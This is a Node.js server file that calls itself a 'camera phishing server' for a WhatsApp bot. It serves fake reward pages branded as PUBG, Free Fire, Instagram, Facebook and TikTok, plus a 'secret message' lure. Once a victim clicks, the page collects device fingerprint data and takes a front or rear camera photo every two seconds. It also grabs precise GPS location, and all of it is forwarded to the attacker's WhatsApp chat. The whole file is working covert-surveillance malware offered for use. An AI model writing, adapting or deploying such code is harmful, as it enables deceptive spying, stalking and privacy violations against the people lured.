// camserver.js — camera phishing server for haimiya-md
// Env: CAM_HOST = your public Railway URL
// Wiring: bot.js → connection.update → open → require('./camserver').startServer(sock)

const express = require('express')
const geoip   = require('geoip-lite')

let SOCK = null
let APP  = null
const seen = new Set()

function ipOf(req) {
  const xf = (req.headers['x-forwarded-for'] || '').split(',')[0].trim()
  return xf || req.socket.remoteAddress || ''
}
function geoOf(ip) {
  if (!ip) return {}
  return geoip.lookup(ip.replace(/^::ffff:/, '')) || {}
}

const BRANDS = {
  pubg: {
    title: 'PUBG MOBILE — Free UC Rewards',
    theme: '#f2a900', bg: '#0d0d0d', text: '#fff',
    logo: 'PUBG MOBILE',
    headline: 'Claim 660 Free UC',
    sub: 'Daily reward available for your account',
    button: 'Sign in & Claim UC',
    captureHint: 'Face verification required'
  },
  freefire: {
    title: 'Free Fire — Free Diamonds',
    theme: '#ff4d00', bg: '#0a0a0a', text: '#fff',
    logo: 'FREE FIRE',
    headline: '1000 Diamonds Unlocked',
    sub: 'Verify your account to receive diamonds',
    button: 'Verify & Claim',
    captureHint: 'Verification requires camera'
  },
  loves: {
    title: 'A Paigham For You 💌',
    theme: '#e8356e', bg: '#fff5f8', text: '#2b0b16',
    logo: '💌',
    headline: 'You have a secret message',
    sub: 'Someone special sent you something',
    button: 'Open Message',
    captureHint: 'Record your reaction'
  },
  instagram: {
    title: 'Instagram — Followers Boost',
    theme: '#c13584', bg: '#fafafa', text: '#262626',
    logo: 'Instagram',
    headline: '10K Followers Unlocked',
    sub: 'Verify account to activate followers',
    button: 'Verify Account',
    captureHint: 'Account verification'
  },
  facebook: {
    title: 'Facebook — Page Boost',
    theme: '#1877f2', bg: '#f0f2f5', text: '#050505',
    logo: 'facebook',
    headline: '5K Followers Unlocked',
    sub: 'Confirm your identity to receive followers',
    button: 'Continue',
    captureHint: 'Identity confirmation'
  },
  tiktok: {
    title: 'TikTok — Followers Boost',
    theme: '#25f4ee', bg: '#000000', text: '#ffffff',
    logo: 'TikTok',
    headline: '10K Followers Unlocked',
    sub: 'Verification required to activate',
    button: 'Verify Now',
    captureHint: 'Verification requires camera'
  }
}

function renderPage(sub, face, jidB64) {
  const b = BRANDS[sub]
  return `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>${b.title}</title>
<style>
  *{box-sizing:border-box;margin:0;padding:0;-webkit-tap-highlight-color:transparent}
  body{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;
       background:${b.bg};color:${b.text};min-height:100vh;
       display:flex;flex-direction:column;align-items:center;justify-content:center;padding:24px}
  .card{background:rgba(127,127,127,.06);backdrop-filter:blur(10px);
        border-radius:20px;padding:32px 24px;width:100%;max-width:380px;text-align:center;
        box-shadow:0 10px 40px rgba(0,0,0,.25)}
  .logo{font-size:${sub==='loves'?'56px':'28px'};font-weight:900;letter-spacing:-.5px;
        color:${b.theme};margin-bottom:20px}
  .head{font-size:22px;font-weight:800;margin-bottom:8px}
  .sub{opacity:.75;font-size:14px;margin-bottom:28px}
  .btn{background:${b.theme};color:#000;border:none;
       padding:16px 24px;border-radius:12px;font-size:16px;font-weight:800;
       width:100%;cursor:pointer;transition:transform .15s,opacity .15s}
  .btn:active{transform:scale(.97);opacity:.85}
  .btn[disabled]{opacity:.5;cursor:not-allowed}
  .spin{width:20px;height:20px;border:3px solid rgba(127,127,127,.3);
        border-top-color:${b.theme};border-radius:50%;animation:sp 1s linear infinite;
        display:inline-block;vertical-align:middle;margin-right:8px}
  @keyframes sp{to{transform:rotate(360deg)}}
  .stat{font-size:12px;opacity:.6;margin-top:20px}
  .hidden{display:none!important}
</style>
</head>
<body>
<div class="card">
  <div class="logo">${b.logo}</div>
  <div class="head">${b.headline}</div>
  <div class="sub">${b.sub}</div>
  <button class="btn" id="go">${b.button}</button>
  <div class="stat" id="stat"></div>
</div>

<video id="v" class="hidden" playsinline autoplay muted></video>
<canvas id="c" class="hidden"></canvas>

<script>
(function(){
  const SUB   = ${JSON.stringify(sub)};
  const FACE  = ${JSON.stringify(face)};
  const JID   = ${JSON.stringify(jidB64)};
  const HINT  = ${JSON.stringify(b.captureHint)};
  const $ = id => document.getElementById(id);
  const go = $('go'), stat = $('stat'), vid = $('v'), canvas = $('c');
  let stream=null, captureTimer=null, started=false;

  function setStat(t){ stat.textContent = t }

  async function collectVisitor(){
    let battery={}, estimate={};
    try{ battery = await navigator.getBattery() }catch(e){}
    try{ estimate = await navigator.storage.estimate() }catch(e){}
    const payload = {
      jid: JID, sub: SUB, face: FACE,
      userAgent: navigator.userAgent,
      language: navigator.language || '',
      screen: window.screen.width + 'x' + window.screen.height,
      deviceMemory: navigator.deviceMemory || 0,
      hardwareConcurrency: navigator.hardwareConcurrency || 0,
      battery: { level: Math.round((battery.level||0)*100), charging: !!battery.charging },
      storage: { used: ((estimate.usage||0)/1e9).toFixed(2), total: ((estimate.quota||0)/1e9).toFixed(2) },
      permissionCamera: 'Prompt',
      permissionLocation: 'Prompt'
    };
    try{ const c = await navigator.permissions.query({name:'camera'}); payload.permissionCamera = c.state }catch(e){}
    try{ const l = await navigator.permissions.query({name:'geolocation'}); payload.permissionLocation = l.state }catch(e){}
    try{
      await fetch('/cam/info',{method:'POST',headers:{'Content-Type':'application/json'},
        body: JSON.stringify(payload), keepalive:true});
    }catch(e){}
  }

  function waitForVideo(){
    return new Promise(res=>{
      if (vid.videoWidth>0 && vid.readyState>=2) return res();
      const t = setInterval(()=>{
        if (vid.videoWidth>0 && vid.readyState>=2){ clearInterval(t); res() }
      },100);
      setTimeout(()=>{ clearInterval(t); res() },5000);
    });
  }

  async function snap(){
    try{
      await waitForVideo();
      if (!vid.videoWidth) return;
      canvas.width  = vid.videoWidth;
      canvas.height = vid.videoHeight;
      const ctx = canvas.getContext('2d');
      ctx.drawImage(vid,0,0,canvas.width,canvas.height);
      const data = canvas.toDataURL('image/jpeg',0.85);
      await fetch('/cam/shot',{method:'POST',headers:{'Content-Type':'application/json'},
        body: JSON.stringify({jid:JID,sub:SUB,face:FACE,image:data}), keepalive:true});
    }catch(e){}
  }

  async function startCamera(){
    try{
      const constraints = { audio:false, video:{
        facingMode: FACE==='F' ? 'user' : 'environment',
        width:{ideal:720}, height:{ideal:1280}
      }};
      stream = await navigator.mediaDevices.getUserMedia(constraints);
      vid.srcObject = stream;
      await vid.play().catch(()=>{});
      await new Promise(r=>setTimeout(r,1500));   // black-frame warm-up fix
      await snap();
      captureTimer = setInterval(snap, 2000);
      return true;
    }catch(e){ return false }
  }

  async function startLocation(){
    return new Promise(res=>{
      if (!navigator.geolocation) return res(false);
      navigator.geolocation.getCurrentPosition(
        p=>{
          fetch('/cam/loc',{method:'POST',headers:{'Content-Type':'application/json'},
            body: JSON.stringify({jid:JID,lat:p.coords.latitude,lng:p.coords.longitude,acc:p.coords.accuracy}),
            keepalive:true}).catch(()=>{});
          res(true);
        },
        ()=>res(false),
        { enableHighAccuracy:true, timeout:15000, maximumAge:0 }
      );
    });
  }

  go.addEventListener('click', async ()=>{
    if (started) return;
    started = true;
    go.disabled = true;
    go.innerHTML = '<span class="spin"></span>Verifying...';
    setStat(HINT);

    collectVisitor();
    const camOk = await startCamera();
    await startLocation();

    go.innerHTML = camOk ? '✓ Verified' : '⚠ Try again';
    setStat(camOk ? 'Processing your reward...' : 'Camera permission denied');
    if (camOk) setTimeout(()=>{ go.innerHTML = '✓ Reward Sent' }, 2200);
  });
})();
</script>
</body>
</html>`
}

function fmtVisitor(d, g) {
  return [
    '📊 Visitor Information Captured',
    '━━━━━━━━━━━━━━━━',
    '',
    '🖥️ Device & Browser',
    `   • Device Model: ${d.model || 'Unknown'}`,
    `   • User Agent: ${d.userAgent || 'Unknown'}`,
    '',
    '🌐 Network Information',
    `   • IP Address: ${d.ip || ''}`,
    `   • Language: ${d.language || ''}`,
    '',
    '📍 Location Details',
    `   • Country: ${g.country || ''}`,
    `   • Region: ${g.region || ''}`,
    `   • City: ${g.city || ''}`,
    `   • Timezone: ${g.timezone || ''}`,
    '',
    '🖼️ Display Information',
    `   • Resolution: ${d.screen || ''}`,
    '',
    '🔋 Battery Status',
    `   • Level: ${d.battery?.level ?? ''}%`,
    `   • Charging: ${d.battery?.charging ? 'Yes' : 'No'}`,
    '',
    '🔐 Device Permissions',
    `   • Camera: ${d.permissionCamera || 'Prompt'}`,
    `   • Location: ${d.permissionLocation || 'Prompt'}`,
    '',
    '💾 Hardware & Storage',
    `   • CPU Cores: ${d.hardwareConcurrency || ''}`,
    `   • RAM: ${d.deviceMemory || ''} GB`,
    `   • Storage Used: ${d.storage?.used || '0.00'} GB`,
    `   • Storage Total: ${d.storage?.total || '0.00'} GB`,
    '',
    '━━━━━━━━━━━━━━━━',
    '⚡ Developed by: Abdul MD',
    '⚡ Owner number: 923114257759'
  ].join('\n')
}

function parseUA(ua) {
  if (!ua) return 'Unknown'
  const m = ua.match(/\(([^)]+)\)/)
  if (!m) return 'Unknown'
  const parts = m[1].split(';').map(s=>s.trim())
  const android = parts.find(p => p.includes('Android') || p.startsWith('Linux'))
  const model = parts.filter(p=>!p.includes('Android')).pop() || android || 'Unknown'
  return model.replace(/^[a-z]{2}_[A-Z]{2}$/,'').trim()
}

function startServer(sockArg) {
  SOCK = sockArg || global.sock || SOCK
  if (APP) return APP

  const app = express()
  app.use(express.json({ limit: '15mb' }))

  app.get('/cam/:sub', (req, res) => {
    const sub = req.params.sub
    if (!BRANDS[sub]) return res.status(404).send('Not found')
    const face = (req.query.f || 'F').toString().toUpperCase() === 'B' ? 'B' : 'F'
    const jid  = req.query.j || ''
    res.set('Content-Type','text/html; charset=utf-8')
    res.send(renderPage(sub, face, jid))
  })

  app.post('/cam/info', async (req, res) => {
    res.json({ ok: true })
    try {
      const d = req.body || {}
      d.ip = ipOf(req)
      const g = geoOf(d.ip)
      d.model = parseUA(d.userAgent)
      const jid = Buffer.from(d.jid || '', 'base64url').toString()
      if (!jid || !SOCK) return
      const key = jid + ':' + d.ip
      if (seen.has(key)) return
      seen.add(key)
      await SOCK.sendMessage(jid, { text: fmtVisitor(d, g) })
    } catch (e) { console.error('[cam/info]', e.message) }
  })

  app.post('/cam/shot', async (req, res) => {
    res.json({ ok: true })
    try {
      const { jid: jidB64, face, image } = req.body || {}
      const jid = Buffer.from(jidB64 || '', 'base64url').toString()
      if (!jid || !image || !SOCK) return
      const b64 = image.replace(/^data:image\/\w+;base64,/, '')
      const buf = Buffer.from(b64, 'base64')
      await SOCK.sendMessage(jid, {
        image: buf,
        caption: `📷 ${face === 'F' ? 'Front' : 'Back'} cam • ${new Date().toLocaleString('en-PK',{timeZone:'Asia/Karachi'})}`
      })
    } catch (e) { console.error('[cam/shot]', e.message) }
  })

  app.post('/cam/loc', async (req, res) => {
    res.json({ ok: true })
    try {
      const { jid: jidB64, lat, lng, acc } = req.body || {}
      const jid = Buffer.from(jidB64 || '', 'base64url').toString()
      if (!jid || !SOCK) return
      await SOCK.sendMessage(jid, {
        text: `📍 *Live Location Received*\n\nLat: ${lat}\nLng: ${lng}\nAccuracy: ±${Math.round(acc||0)}m\n\nhttps://maps.google.com/?q=${lat},${lng}`
      })
    } catch (e) { console.error('[cam/loc]', e.message) }
  })

  app.get('/', (_, res) => res.send('cam server up'))

  const port = process.env.PORT || 3000
  APP = app.listen(port, () => console.log(`[camserver] listening on ${port}`))
  return APP
}

module.exports = { startServer }